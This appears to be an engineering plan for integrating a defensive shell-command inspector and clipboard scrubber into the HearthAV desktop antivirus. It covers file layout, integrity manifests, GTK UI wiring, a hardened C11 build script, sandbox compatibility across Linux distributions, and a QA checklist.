# HearthShell → HearthAV Drop-In Engineering Integration Plan

**Document ID:** `HEARTHAV_INTEGRATION_PLAN.md`  
**Program:** HearthAV Research Branch 4 — **HearthShell** (Cycle 8 Production Deliverable)  
**Target Upstream Baseline:** `HearthAV` `4.1.0~rc2~dev6.1` (upstream tree remained strictly untouched throughout Cycles 1–8; `git status` clean, `48/48` upstream suites / `693/693` tests passing)  
**Verified Artifacts Source:** `research_bash_inspector/blue/` (`10` Python modules, `5` C11 source/header files, `3` compiled native binaries, `7` unit suites / `200/200` passing tests)  
**Master Verification Status:** **PASS** (`14/14` hypotheses `H1–H14` verified; see [`master_verification_summary.json`](file:///home/self/Repo/Security/HearthAV%20Research%201/research_bash_inspector/reports/master_verification_summary.json))

---

## 1. Integration Scope & Non-Negotiable Upstream Invariants

This document specifies the exact, drop-in engineering blueprint to integrate **HearthShell** (offline, zero-execution, escape-proof Bash Command Inspector & atomic clipboard scrubber) into upstream `HearthAV` while preserving **every** existing upstream security, packaging, and UX invariant:

1. **Zero Upstream Regressions:** All `48` existing upstream test suites (`693` tests across `HearthAV/test_*.py`, `apparmor/test_session.py`, `lsm/test_desk.py`, `python-policy/test_launcher.py`, `sandbox/test_sandbox.py`) must continue passing with `0` skipped or altered expectations.
2. **Off-UI-Thread GTK3 Discipline (`desktop.py`):** All untrusted command analysis, sandbox IPC, and Rust `hearth-scan-worker` handoffs execute strictly off the GTK main loop (`threading.Thread(daemon=True)` → `GLib.idle_add`), checking `if self.closed: return False`.
3. **Zero Untrusted Parsing in Ring 1 (`desktop.py`):** `HearthAV/desktop.py` (which holds X11/Wayland display and session handles) never parses raw clipboard bytes or executes Python `hearthprobe.py` in-process. All untrusted parsing runs inside the native C11 **Landlock ABI v1..v10 + 265-insn Seccomp-BPF + MDWE** worker (`hs_sandbox_launcher`), attested via parent `/proc/<pid>/status` before any IPC payload is sent.
4. **Zero-Conflict Reuse of `hearth-scan-worker`:** HearthShell reuses the existing compiled Rust `hearth-scan-worker` binary (`/usr/lib/hearthav-core/hearth-scan-worker` when installed, or `HearthAV/core/target/release/hearth-scan-worker` in source checkouts) via an independent per-UI-session sibling `SOCK_SEQPACKET` + sealed `O_RDONLY` `memfd` channel—never contending with `hearthd` or `monitor.py` sockets and never writing clipboard bytes to disk.
5. **Reproducible, Script-Free Debian Packaging & `guard.py` Integrity:** Every added Python module and compiled ELF artifact is registered in `guard.SOURCES` / `guard.EXEC`, compiled with hardened flags (`-std=c11 -O3 -Wall -Wextra -Werror -fstack-protector-strong -D_FORTIFY_SOURCE=2 -Wl,-z,relro,-z,now,-z,noexecstack`), verified by `package.py` ELF architecture checks, and hashed into `/usr/share/hearthav/integrity.json`.
6. **Works Without Unprivileged User Namespaces:** Mandatory Rings 2–4 confinement requires **zero** `CLONE_NEWUSER` privileges, running cleanly on Ubuntu 24.04+ (`kernel.apparmor_restrict_unprivileged_userns=1`), Debian, Fedora Workstation, and SteamOS rootless Podman (`HOME_ONLY`) mode.

---

## 2. Exact File Placement Map & `guard.py` Integrity Registration

### 2.1 Source Tree & Installed Filesystem Layout

During integration, copy the verified production modules from `research_bash_inspector/blue/` into `HearthAV/` with the exact target layout below:

| Research Source (`research_bash_inspector/blue/`) | Upstream Source Path (`HearthAV/`) | Installed `.deb` Path (`guard.py`) | Mode | Role & Pillar |
| :--- | :--- | :--- | :---: | :--- |
| `hearthshell_lex.py` | `HearthAV/hearthshell_lex.py` | `/usr/lib/hearthav/hearthshell_lex.py` | `0644` | Pillar A: `ctypes` loader for `libhs_lex_core.so` |
| `hearthshell_parser.py` | `HearthAV/hearthshell_parser.py` | `/usr/lib/hearthav/hearthshell_parser.py` | `0644` | Pillar A: Zero-exec POSIX/GNU Bash AST & VT100 spoof diff |
| `hearthshell_deobf.py` | `HearthAV/hearthshell_deobf.py` | `/usr/lib/hearthav/hearthshell_deobf.py` | `0644` | Pillar B: Bounded symbolic Bash deobfuscator & unwrapper |
| `hearthshell_translate.py` | `HearthAV/hearthshell_translate.py` | `/usr/lib/hearthav/hearthshell_translate.py` | `0644` | Pillar C: Offline deterministic Effect-IR → plain-English translator |
| `hearthshell_probe_bridge.py` | `HearthAV/hearthshell_probe_bridge.py` | `/usr/lib/hearthav/hearthshell_probe_bridge.py` | `0644` | Pillar D: Multi-view HearthProbe + Rust `hearth-scan-worker` fusion |
| `hearthshell_sandbox.py` | `HearthAV/hearthshell_sandbox.py` | `/usr/lib/hearthav/hearthshell_sandbox.py` | `0644` | Pillar E: Ring-1 sandbox broker, `/proc` attestation & sibling Rust client |
| `hearthshell_sandbox_worker.py` | `HearthAV/hearthshell_sandbox_worker.py` | `/usr/lib/hearthav/hearthshell_sandbox_worker.py` | `0644` | Pillar E: Confined worker entrypoint (Phase-2 Landlock + Seccomp) |
| `hearthshell_clipboard.py` | `HearthAV/hearthshell_clipboard.py` | `/usr/lib/hearthav/hearthshell_clipboard.py` | `0644` | Pillar E: Atomic multi-selection scrubber, HTML auditor & manager detector |
| `hearthshell_gui_panel.py` | `HearthAV/hearthshell_gui_panel.py` | `/usr/lib/hearthav/hearthshell_gui_panel.py` | `0644` | Pillar E: Hardened GTK3 `CommandInspectorPanel` & `CommandInspectorController` |
| `hearthshell_engine.py` | `HearthAV/hearthshell_engine.py` | `/usr/lib/hearthav/hearthshell_engine.py` | `0644` | Pillar F: Unified `HearthShellEngine` orchestrator & CLI |
| `hs_lex_core.h`, `hs_lex_core.c` | `HearthAV/hearthshell/hs_lex_core.{h,c}` | *(build-time source only)* | `0644` | Pillar A: Zero-malloc C11 visual de-spoofer & Pango escaper |
| `hs_confinement.h`, `hs_confinement.c` | `HearthAV/hearthshell/hs_confinement.{h,c}` | *(build-time source only)* | `0644` | Pillar E: Landlock ABI v1..v10, 265-insn Seccomp-BPF & MDWE |
| `hs_sandbox_launcher.c` | `HearthAV/hearthshell/hs_sandbox_launcher.c` | *(build-time source only)* | `0644` | Pillar E: Rings 2–3 native pre-exec launcher (`setsid`, FD scrub, RLIMIT) |
| `libhs_lex_core.so` *(built)* | `HearthAV/libhs_lex_core.so` | `/usr/lib/hearthav/libhs_lex_core.so` | `0755` | Compiled C11 visual de-spoofer shared library (`61,360` B) |
| `libhs_confinement.so` *(built)* | `HearthAV/libhs_confinement.so` | `/usr/lib/hearthav/libhs_confinement.so` | `0755` | Compiled C11 Phase-2 confinement shared library (`21,048` B) |
| `hs_sandbox_launcher` *(built)* | `HearthAV/hs_sandbox_launcher` | `/usr/lib/hearthav/hs_sandbox_launcher` | `0755` | Compiled C11 PIE worker launcher binary (`30,704` B) |
| `test_hearthshell_*.py` (7 suites) | `HearthAV/test_hearthshell_*.py` | *(repo / CI test suite only)* | `0644` | `200` unit & regression tests across Pillars A–G |

### 2.2 Path Resolution Adaptation (Installed vs Source Checkout)

In `research_bash_inspector/blue/`, binary discovery defaults to `_BLUE_DIR` and `DEFAULT_HEARTHAV_DIR`. When integrating into `HearthAV/`:
- **`libhs_lex_core.so`, `libhs_confinement.so`, `hs_sandbox_launcher`:** Resolve relative to `Path(__file__).resolve().parent` (`scanner.HERE`, which equals `/usr/lib/hearthav` on `.deb` installs, `/opt/hearthav` on SteamOS, or the repository root in dev checkouts).
- **Compiled Rust `hearth-scan-worker` Discovery Order (`hearthshell_sandbox.py` & `hearthshell_probe_bridge.py`):**
  1. Explicit `rust_worker_bin` argument if provided.
  2. `/usr/lib/hearthav-core/hearth-scan-worker` (packaged `hearthav-core` unified path, matching `monitor.py:206` and `guard.UNIFIED_COMMANDS`).
  3. `HERE / "core" / "target" / "release" / "hearth-scan-worker"` (source checkout release build).
  4. **Graceful Optional Mode if `hearthav-core` Not Installed:** If the optional `hearthav-core` package is not installed on a base `.deb` system, HearthShell still executes confined in-worker Python `HearthProbe` + Pillars A–C with full Landlock/Seccomp containment and surfaces an informational note (`"Rust YARA-X worker optional: install hearthav-core for deep binary scanning"`). When `hearthav-core` IS present, `SiblingRustScanClient` must fail closed (kill/respawn) on any malformed/incomplete frame rather than silently bypassing it.
- **Phase-1 Landlock Allowlist in `hs_sandbox_launcher.c`:** Allow read-only access to the exact `HERE` directory (`/usr/lib/hearthav` or `/opt/hearthav` or checkout root) containing `hearthshell_*.py`, `hearthprobe*.py`, `libhs_lex_core.so`, and `libhs_confinement.so`, plus standard system Python/glibc read-only paths (`/usr/lib/python3*`, `/usr/lib/x86_64-linux-gnu`, `/lib*`, `/etc/ld.so.cache`)—strictly zero `/home`, zero `/tmp`, zero write rights, zero network.

### 2.3 Required `HearthAV/guard.py` & `HearthAV/package.py` Manifest Updates

1. **`HearthAV/guard.py` (`L42-48`, `L87`):**
   - Append the 10 `hearthshell_*.py` modules plus the 3 native ELF binaries (`libhs_lex_core.so`, `libhs_confinement.so`, `hs_sandbox_launcher`) to `SOURCES`:
     ```python
     # In guard.py SOURCES tuple:
     "hearthshell_lex.py", "hearthshell_parser.py", "hearthshell_deobf.py",
     "hearthshell_translate.py", "hearthshell_probe_bridge.py", "hearthshell_sandbox.py",
     "hearthshell_sandbox_worker.py", "hearthshell_clipboard.py",
     "hearthshell_gui_panel.py", "hearthshell_engine.py",
     "libhs_lex_core.so", "libhs_confinement.so", "hs_sandbox_launcher",
     ```
   - Add `hs_sandbox_launcher`, `libhs_lex_core.so`, and `libhs_confinement.so` to `EXEC` (so `package.py:130-136` enforces ELF `e_machine` matching `amd64`/`arm64`/etc. and sets mode `0755`, and `guard.verify()` authenticates their SHA-256 digests in `/usr/share/hearthav/integrity.json`).
   - If building a version-pinned edition (`LSM`, `SESSION`, or `SYSTEM_PYTHON`), add the 10 `hearthshell_*` modules to `BYTECODE` in `guard.py:98-103` so checked-hash `.pyc` files are deterministically generated and verified.
2. **`HearthAV/package.py` (`L130-136`):**
   - No structural change needed once the 3 native ELF files are in `guard.EXEC` (`package.py` already inspects `engine[:6] == b"\x7fELF\x02\x01"` and `int.from_bytes(engine[18:20], "little") == machine`).
   - Verify `guard.MAX` comfortably exceeds the largest HearthShell file (`hearthshell_deobf.py` is `274,468` bytes; all 13 added files total `~1.01 MiB`, well within `installer.py:70`'s `4 MiB` `.deb` read cap once `xz`-compressed to `~280 KiB`).

---

## 3. Exact `HearthAV/desktop.py` UI Wiring Blueprint

All line references correspond to [`HearthAV/desktop.py`](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/desktop.py) (`1,984` lines) and [`hearthshell_gui_panel.py`](file:///home/self/Repo/Security/HearthAV%20Research%201/research_bash_inspector/blue/hearthshell_gui_panel.py) (`CommandInspectorPanel`).

### 3.1 Imports & CSS Theme Preservation (`desktop.py:18-80`)

- Import `hearthshell_engine` lazily or at top-level alongside `investigation` and `audit`:
  ```python
  import hearthshell_engine
  import hearthshell_gui_panel
  ```
- **Preserve `#hearth` CSS Theme:** `CommandInspectorPanel.__init__()` automatically calls `hearthshell_gui_panel.install_hearthshell_css()`, which registers `HEARTHSHELL_CSS` scoped strictly under `#hearth` (`.hs-banner`, `.clip-safe`/`.clip-warning`/`.clip-critical`, `.hero.verdict-safe`..`.verdict-critical`, `textview.cmd-input`, `textview.cmd-preview`, `.hs-pill`) at `GTK_STYLE_PROVIDER_PRIORITY_APPLICATION`. None of its selectors collide with existing `desktop.py` rules (`#hearth .hero`, `.panel`, `.side`, `.review`, `.scan`).

### 3.2 Sidebar Navigation Entry & `Gtk.Stack` Registration (`desktop.py:226-265`)

1. **Add `"Inspect a command"` to the `EVERYDAY` Sidebar Section (`desktop.py:226-254`):**
   ```python
   for name, icon in (
       ("Overview", "go-home-symbolic"),
       ("Inspect a command", "utilities-terminal-symbolic"),
       ("Activity", "view-list-symbolic"),
       ("Protection", "security-high-symbolic"),
       ("Investigate", "system-search-symbolic"),
       ("Network", "network-wired-symbolic"),
       ("Advanced", "preferences-system-symbolic"),
       ("Quick guide", "help-browser-symbolic"),
   ):
   ```
   - Keep `"Inspect a command"` **visible even when `HOME_ONLY` is `True`** (SteamOS mode)—it requires no root daemon or host process monitoring.
   - Add tooltip on the nav button:
     ```python
     if name == "Inspect a command":
         nav.set_tooltip_text(
             "Safely inspect copied shell commands before pasting into Terminal. Shortcut: Ctrl+K."
         )
     ```
2. **Instantiate `HearthShellEngine` & Bind `CommandInspectorPanel` into `self.stack` (`desktop.py:257-266`):**
   ```python
   self.hearthshell_engine = hearthshell_engine.HearthShellEngine(
       use_sandbox=True,
       use_rust_worker=True,
       clipboard_backend=hearthshell_gui_panel.hs_clip.GtkClipboardBackend(window=self),
   )
   self.command_inspector_panel = self.hearthshell_engine.create_gtk_panel(window=self)
   self.stack.add_named(
       scroll(self.command_inspector_panel),
       hearthshell_gui_panel.CommandInspectorPanel.STACK_PAGE_TITLE,  # "Inspect a command"
   )
   ```
   *Note:* `HearthShellEngine` initializes the confined sandbox worker **lazily** on the first inspection request, so `HearthAV` GUI startup time (`desktop.py` launch) incurs **`0 ms`** added cold-start overhead and `0` extra RAM until the user inspects a command.

### 3.3 Overview Quick-Action Card & Keyboard Shortcut (`desktop.py:288-296`, `L326-347`)

- **Overview Quick-Action Card (`desktop.py:326-347`):** Add a fourth card to the `actions` box (or a clean 2×2 grid using `Gtk.Grid(column_homogeneous=True, row_spacing=10, column_spacing=10)` so labels wrap comfortably at `980×680`):
  ```python
  ("Inspect a command", "Check a copied shell command before pasting into Terminal",
   "utilities-terminal", lambda *_: self.show_page("Inspect a command")),
  ```
- **Keyboard Shortcut (`desktop.py:288-296`):** Extend `Window.shortcut()` with `Ctrl+K` to jump straight to `"Inspect a command"` (without interfering with `Ctrl+I` for `"Investigate"` or `Ctrl+V` inside `CommandInspectorPanel`'s intake gate):
  ```python
  if mod == Gdk.ModifierType.CONTROL_MASK and event.keyval == Gdk.KEY_k:
      self.show_page("Inspect a command")
      return True
  ```

### 3.4 Wayland `focus-in-event` Re-Scrub Hook & `GLib.idle_add` Thread Invariant

- **Wayland Focus-Regain Re-Scrub (`RS-07`):** Passing `window=self` into `create_gtk_panel(window=self)` automatically connects `self.connect("focus-in-event", self.command_inspector_panel._on_window_focus_in)`. When a Wayland compositor rejects an unfocused clipboard overwrite (`scrub_verified == False`), `pending_scrub_on_focus` arms; the instant the user returns focus to the HearthAV window, `focus-in-event` automatically re-runs the atomic 3-phase scrub and updates the Clipboard Safety Banner via `GLib.idle_add`.
- **Off-UI-Thread Invariant:** `CommandInspectorController.inspect_async()` runs `self.hearthshell_engine._analyze_raw_for_controller` in a `threading.Thread(daemon=True)` and marshals UI updates strictly through `ui_dispatch=GLib.idle_add`, checking `if self.closed: return False`—identical to `desktop.py`'s `self.refresh()` and `self.load_review()` discipline.
- **Zero `set_markup()` / Zero Raw Display Leaks:** All labels in `CommandInspectorPanel` call `.set_text()` on C11-sanitized strings (`hearthshell_lex.escape_display(..., escape_pango_xml=True)`), and `Gtk.TextView` uses programmatic `Gtk.TextTag` spans with `drag_dest_unset()`, `drag_source_unset()`, `remove_selection_clipboard(PRIMARY)`, and `copy-clipboard`/`cut-clipboard`/`populate-popup` interception.

### 3.5 Clean Window Shutdown & Worker Teardown (`desktop.py:1966-1975`)

Update `Window.shutdown()` to terminate both the confined sandbox worker and the sibling Rust `hearth-scan-worker` cleanly (preventing orphan processes or lingering timers):
```python
def shutdown(self, *_):
    self.cancel_scan()
    if self.watcher:
        self.watcher.terminate()
    if getattr(self, "command_inspector_panel", None) is not None:
        self.command_inspector_panel.shutdown()
    if getattr(self, "hearthshell_engine", None) is not None:
        self.hearthshell_engine.close()
    GLib.source_remove(self.timer)
    self.closed = True
    if not (self.busy or self.loading):
        self.log.close()
    if Gtk.main_level():
        Gtk.main_quit()
```

### 3.6 Zero-Conflict Reuse of `hearth-scan-worker`

| Consumer | Binary Path | Channel & Lifecycle | Isolation |
| :--- | :--- | :--- | :--- |
| Upstream `monitor.py` / `hearthd` | `/usr/lib/hearthav-core/hearth-scan-worker` | System/service-owned `SOCK_SEQPACKET` pair | Service UID / `hearth-agent.slice` |
| **HearthShell (`SiblingRustScanClient`)** | `/usr/lib/hearthav-core/hearth-scan-worker` (fallback: `HERE/core/target/release/hearth-scan-worker`) | Private per-GUI-window `socketpair(AF_UNIX, SOCK_SEQPACKET)` + sealed `O_RDONLY` `memfd` (`RAYON_NUM_THREADS=1`, `~25.4 MiB` RSS) | Independent desktop-user child with Landlock + Seccomp-BPF + W^X; zero shared sockets, zero shared temp files, zero lock contention |

Because `hearth-scan-worker` is stateless, read-only, single-threaded (`RAYON_NUM_THREADS=1`), and takes zero path arguments, spawning a private sibling worker from `desktop.py` (lazily on first command inspection and closed on `Window.shutdown()`) creates **zero conflict** with `hearthd` or `hearthav-monitor@`.

---

## 4. Build, Packaging, AppArmor & Systemd Integration

### 4.1 Native C11 Build Script Integration (`build.sh` & `build-core.py`)

Add a dedicated `build-hearthshell.sh` (modeled directly on [`HearthAV/build.sh`](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/build.sh), rejecting root builds, using atomic `mktemp` + `mv -f`, and strict C11 hardening flags) and invoke it from `build.sh` (or the top-level package build workflow):

```sh
#!/bin/sh
# SPDX-License-Identifier: GPL-2.0-only
set -eu
cd "$(dirname "$0")"
if [ "$(id -u)" -eq 0 ]; then echo 'Build as a regular account.' >&2; exit 2; fi

CFLAGS="-std=c11 -O3 -Wall -Wextra -Werror -fstack-protector-strong -D_FORTIFY_SOURCE=2"
LDFLAGS="-Wl,-z,relro,-z,now,-z,noexecstack"

# 1. libhs_lex_core.so (Pillar A C11 zero-malloc visual de-spoofer & escaper)
out1=$(mktemp ./libhs_lex_core.so.XXXXXXXX)
trap 'rm -f -- "$out1" "${out2:-}" "${out3:-}"' EXIT
cc $CFLAGS -fPIC -shared $LDFLAGS hearthshell/hs_lex_core.c -o "$out1"
chmod 0755 "$out1"

# 2. libhs_confinement.so (Pillar E Landlock ABI v1..v10 + 265-insn Seccomp-BPF + MDWE)
out2=$(mktemp ./libhs_confinement.so.XXXXXXXX)
cc $CFLAGS -fPIC -shared $LDFLAGS hearthshell/hs_confinement.c -o "$out2"
chmod 0755 "$out2"

# 3. hs_sandbox_launcher (Pillar E Rings 2-3 native launcher)
out3=$(mktemp ./hs_sandbox_launcher.XXXXXXXX)
cc $CFLAGS -fPIE -pie $LDFLAGS hearthshell/hs_sandbox_launcher.c hearthshell/hs_confinement.c -o "$out3"
chmod 0755 "$out3"

mv -f -- "$out1" libhs_lex_core.so
mv -f -- "$out2" libhs_confinement.so
mv -f -- "$out3" hs_sandbox_launcher
```

- **`HearthAV/build-core.py`:** **No changes required**—`build-core.py --unified` already stages `/usr/lib/hearthav-core/hearth-scan-worker` into `hearthav-core_*.deb` with reproducible `SOURCE_DATE_EPOCH`, PIC, RELRO, and `SHA256SUMS`.
- **Zero New Runtime APT Dependencies (`package.py`):** `libhs_lex_core.so`, `libhs_confinement.so`, and `hs_sandbox_launcher` link strictly against `libc` (no `libseccomp`, no `liblandlock`, no external C/Python packages). Existing `package.py` `DEPENDENCIES` (`python3 >= 3.10`, `python3-gi`, `gir1.2-gtk-3.0`, `systemd >= 249`, `libnotify-bin`) already satisfy 100% of HearthShell's runtime requirements.

### 4.2 `HearthAV/installer.py` Compatibility

- **`installer.py` (`L68-92`, `L171-177`):** `installer.py` validates `package.PACKAGE` via `package.validate(blob)` and checks trusted parent prefixes for every path in `guard.SOURCES`. Because all HearthShell files install under the existing `/usr/lib/hearthav/` root-owned directory (no new top-level directories, no new privileged sudo commands, no new root daemons), `installer.py` requires **zero privilege expansion** and **zero changes** to `admin()`'s allowlisted commands.
- **No New Systemd Root Units Required:** HearthShell runs strictly on-demand inside the unprivileged desktop user's `desktop.py` GUI process, spawning ephemeral confined child workers (`hs_sandbox_launcher` + sibling `hearth-scan-worker`). The existing user alert relay (`system/hearthav-notify.service`) and `notify-send` continue operating unchanged.

### 4.3 AppArmor & `hearthav-session` Compatibility (`HearthAV/apparmor/`)

When a user launches `HearthAV` inside the opt-in [`HearthAV/apparmor/hearthav-session`](file:///home/self/Repo/Security/HearthAV%20Research%201/HearthAV/apparmor/hearthav-session) profile (`profile hearthav-session-<user>`):
- The profile grants `/** pix,` and `/** rwklm,` (denying only `/home/<user>/Downloads/** mx,`) plus `unix, dbus, signal,`.
- **Execution Path Verification:** `/usr/lib/hearthav/hs_sandbox_launcher`, `/usr/lib/hearthav/libhs_*.so`, `/usr/lib/hearthav-core/hearth-scan-worker`, and `/usr/bin/python3` all reside under `/usr/lib/` and `/usr/bin/` (never under `~/Downloads`), so `/** pix` permits clean execution and library `mmap` under AppArmor without modifying `hearthav-session-alex`.
- **Parent `/proc/<worker_pid>/status` Attestation Under AppArmor:** The profile grants `ptrace (read, readby) peer=hearthav-session-<user>,`, which allows `desktop.py` (Ring 1) to read `/proc/<worker_pid>/status` and `/proc/<worker_pid>/fd` on its child `hs_sandbox_launcher` worker under the same AppArmor label.
- **Ubuntu 24.04+ `unprivileged_userns` AppArmor Policy:** Because HearthShell enforces mandatory Rings 2–4 natively via Landlock + Seccomp-BPF + MDWE without invoking `unshare(CLONE_NEWUSER)`, it never triggers Ubuntu 24.04+'s `apparmor_restrict_unprivileged_userns=1` `EPERM` block.

---

## 5. Distro, Display-Server & Sandbox Compatibility Matrix

| Platform / Environment | Kernel / Sandbox Support (Rings 2–4) | Display / Clipboard Protocol | Rust `hearth-scan-worker` | Verified Compatibility & Notes |
| :--- | :--- | :--- | :--- | :--- |
| **Ubuntu 24.04 LTS+ / Pop!_OS** *(restricted userns=1)* | Landlock ABI v4–v10 + 265-insn Seccomp-BPF + MDWE (**zero userns needed**) | GNOME Wayland (default) or X11 | `/usr/lib/hearthav-core/hearth-scan-worker` | **Tier-1 Supported.** `apparmor_restrict_unprivileged_userns=1` has zero impact on Rings 2–4. Wayland focus-gated scrub + `focus-in-event` re-scrub active. |
| **Debian 12 (Bookworm) / Debian 13 (Trixie)** | Landlock ABI v3–v6+ + Seccomp-BPF + MDWE (on 6.3+) | GNOME/KDE Wayland or X11 | `/usr/lib/hearthav-core/hearth-scan-worker` | **Tier-1 Supported.** `hs_confinement.c` dynamically probes Landlock ABI (`min(kernel_abi, 10)`); on kernels < 6.3 where `PR_SET_MDWE` returns `EINVAL`, Seccomp `BPF_JSET PROT_EXEC` still enforces strict W^X. |
| **Fedora Workstation 40+ (SELinux Enforcing)** | Landlock ABI v4–v10 + Seccomp-BPF + MDWE | GNOME Wayland / KDE Plasma 6 Wayland | Bundled binary (`bin_t` / `lib_t` label) | **Supported (RPM staging).** Self-contained Landlock/Seccomp syscalls require no custom SELinux policy module for unconfined desktop users (`unconfined_t`); ensure `.so` files carry `textrel_shlib_t`/`lib_t` (`-fPIC`, zero text relocations verified). |
| **SteamOS / Steam Deck (`HOME_ONLY` Podman mode, `steam.py`)** | Landlock + Seccomp-BPF stack cleanly inside rootless `podman --cap-drop=all --security-opt=no-new-privileges` | KDE Plasma Wayland (Desktop Mode) or X11 socket mount (`steam.py:34-43`) | Optional `/opt/hearthav/hearth-scan-worker` bind if bundled in image | **Supported with Caveat:** `desktop.py` keeps `"Inspect a command"` visible when `HOME_ONLY == True`. Note: `steam.py:31` does **not** mount `DBUS_SESSION_BUS_ADDRESS` into the Podman container, so Klipper detection inside SteamOS falls back cleanly to `/proc` scan (or container-isolated view, displaying a generic SteamOS KDE Klipper advisory). |
| **GNOME Wayland (Mutter)** | Rings 2–4 active | `wl_data_device` + `wp_primary_selection_v1` (focus-gated) | Supported | **Supported.** Unfocused `None` readbacks never report false-clean; `pending_scrub_on_focus` auto-scrubs on `focus-in-event`. |
| **KDE Plasma Wayland (KWin)** | Rings 2–4 active | `wl_data_device` + Klipper built into `plasmashell` | Supported | **Supported.** Privacy MIME `x-kde-passwordManagerHint=secret` prevents scrub overwrites from polluting Klipper; Klipper pre-capture warning displayed (see Section 6). |
| **Sway / Hyprland (`wlroots` Wayland)** | Rings 2–4 active | `wl_data_device` + `zwlr_data_control_v1` (used by `cliphist`/`wl-paste`) | Supported | **Supported.** Detects `cliphist` and `wl-paste --watch` via `/proc` with zero subprocesses; emits explicit `cliphist wipe` advisory. |
| **X11 (Xfce, MATE, i3, Cinnamon, GNOME-on-Xorg)** | Rings 2–4 active | `CLIPBOARD`, `PRIMARY`, `SECONDARY`, + `XA_CUT_BUFFER0..7` | Supported | **Supported.** Full atomic 4-selection + `CUT_BUFFER0..7` overwrite with synchronized double-pass readback verification. |

*Architecture Note:* Currently `hs_confinement.c`'s Seccomp-BPF allowlist validates `AUDIT_ARCH_X86_64` and `hearth-scan-worker` enforces `x86_64` (`hearth-ipc/src/lib.rs`). Adding `arm64` (`AUDIT_ARCH_AARCH64`) support in a follow-up milestone requires an `#if defined(__aarch64__)` syscall table branch in `hs_confinement.c` and `hearth-ipc` (failing closed on unsupported arches until added).

---

## 6. Clipboard-Manager Compatibility Guide

Linux desktop clipboard managers poll X11 `XFixes` / Wayland `zwlr_data_control_v1` within **10–50 ms** of the user pressing `Ctrl+C` in their browser—**before** the user switches to HearthAV and pastes into HearthShell. HearthShell is strictly transparent about this OS-level timing boundary (`RS-09`):

| Clipboard Manager | Zero-Subprocess Detection (`hearthshell_clipboard.py`) | Honors Privacy Hint on Scrub? | Supports Opt-In History Purge? | Exact HearthShell User Guidance & Behavior |
| :--- | :--- | :---: | :---: | :--- |
| **KDE Klipper** (`plasmashell` / `klipper`) | `/proc` `comm`/`cmdline` + session D-Bus `org.kde.klipper` | **Yes** (`x-kde-passwordManagerHint: secret`) | **Yes** (opt-in D-Bus `clearClipboardHistory`, only after explicit user confirmation) | Scrubs active selections immediately; displays orange/red Klipper history warning stating the pre-paste copy may remain in Klipper history and offers opt-in clear or tray `"Clear History"`. |
| **GNOME GPaste** (`gpaste-daemon`) | `/proc` `gpaste-daemon`/`gpaste-ui`/`gpaste-2` + D-Bus `org.gnome.GPaste*` | **Yes** (`x-gnome-privacy-scope: sensitive`) | **Yes** (opt-in D-Bus `EmptyHistory` or `gpaste-client empty`) | Scrubs active selections; flags GPaste in banner and instructs user to empty GPaste history before pasting into a terminal. |
| **CopyQ** (`copyq`) | `/proc` `copyq` + D-Bus `com.github.hluk.copyq` | **Yes** (`application/x-copyq-ignore: 1`) | No (GUI/CLI-managed) | Scrubs active selections without polluting CopyQ with empty scrub entries; warns user to delete the top item inside CopyQ. |
| **cliphist** + `wl-paste --watch` *(Sway / Hyprland)* | `/proc` `cliphist` / `wl-paste` cmdline | **No** (stores raw `wl-paste` stream into `~/.cache/cliphist/db`) | No | Scrubs active Wayland selections; explicitly warns user to run `cliphist wipe` (or delete newest entry) before opening rofi/wofi/fuzzel clipboard picker. |
| **XFCE Clipman** (`xfce4-clipman`) | `/proc` `xfce4-clipman*` + D-Bus `org.xfce.clipman` | **No** (actively re-syncs/resurrects cleared selections!) | No | Double-pass post-sync verification detects Clipman resurrection immediately and fails closed (`SCRUB_VERIFICATION_FAILED` red banner) instead of falsely claiming the clipboard is clean; instructs user to click `"Clear History"` in Clipman tray. |
| **Diodon / Parcellite / ClipIt / Greenclip** | `/proc` `comm`/`cmdline` + D-Bus (`net.launchpad.Diodon`) | **No** | No | Scrubs active selections, detects resurrection via double-pass readback, and displays manager-specific clear instructions (`greenclip clear`, tray `"Clear History"`). |

---

## 7. Phased Rollout & QA Verification Checklist

### Phase 1 — Native Build & `guard.py` Packaging Integration
- [ ] Copy the 10 `hearthshell_*.py` modules and 5 C11 source/header files from `research_bash_inspector/blue/` into `HearthAV/` per Section 2.1.
- [ ] Update binary discovery paths in `hearthshell_lex.py`, `hearthshell_sandbox.py`, and `hearthshell_probe_bridge.py` to resolve via `Path(__file__).resolve().parent` and `/usr/lib/hearthav-core/hearth-scan-worker`.
- [ ] Add `build-hearthshell.sh` and compile `libhs_lex_core.so`, `libhs_confinement.so`, and `hs_sandbox_launcher` with `-std=c11 -O3 -Wall -Wextra -Werror -fstack-protector-strong -D_FORTIFY_SOURCE=2 -Wl,-z,relro,-z,now,-z,noexecstack`.
- [ ] Register all 13 runtime files in `HearthAV/guard.py` (`SOURCES` + `EXEC` + optional `BYTECODE`) and run `python3 HearthAV/package.py` to verify reproducible `.deb` generation, ELF machine verification, and `guard.verify()` pass.

### Phase 2 — Automated Security, Containment & Regression Gates (CI)
- [ ] Run all 7 HearthShell unit suites (`test_hearthshell_*.py`): require **`200/200` PASS**.
- [ ] Run all 48 upstream HearthAV test suites (`HearthAV/test_*.py`, `apparmor/test_session.py`, `lsm/test_desk.py`, `python-policy/test_launcher.py`, `sandbox/test_sandbox.py`): require **`693/693` PASS (`0` regressions)**.
- [ ] Run live C11 ASan + UBSan + LSan fuzzing (`fuzz_hearthshell_c11.c`, `>= 500,000` iterations): require **`0` crashes, `0` sanitizer violations, `0` Pango/UTF-8 invariant failures**.
- [ ] Run live kernel containment probes (`test_hearthshell_sandbox.py` + `red/gen_sandbox_escape_probes.py`): require **`36/36` C `EPERM` probes** and **`22/22` live kernel probes blocked (`0` escapes)** with parent `/proc/<pid>/status` attestation (`NoNewPrivs=1`, `Seccomp=2`, `CapEff=0`, Landlock ABI active, MDWE active).
- [ ] Run Pango & GTK3 hardening checks (`test_hearthshell_clipboard_gui.py`): require **`0` `Pango.parse_markup()` errors**, **`0` raw ANSI/BiDi/Tag/Pango leaks**, `drag_dest_unset`/`drag_source_unset` active, and `PRIMARY` unbound on `TextBuffer`.
- [ ] Run performance/memory SLA check: C11 `256 KiB` lexer `p99 < 1.0 ms`, warm E2E sandboxed inspection `p99 < 250 ms`, worker peak `VmRSS <= 64 MiB`.

### Phase 3 — `desktop.py` UI Wiring & Headless Smoke Validation
- [ ] Apply the exact `desktop.py` wiring from Section 3 (`"Inspect a command"` nav button, `Gtk.Stack` mount, `Ctrl+K` shortcut, Overview card, `focus-in-event` hook, `Window.shutdown()` teardown).
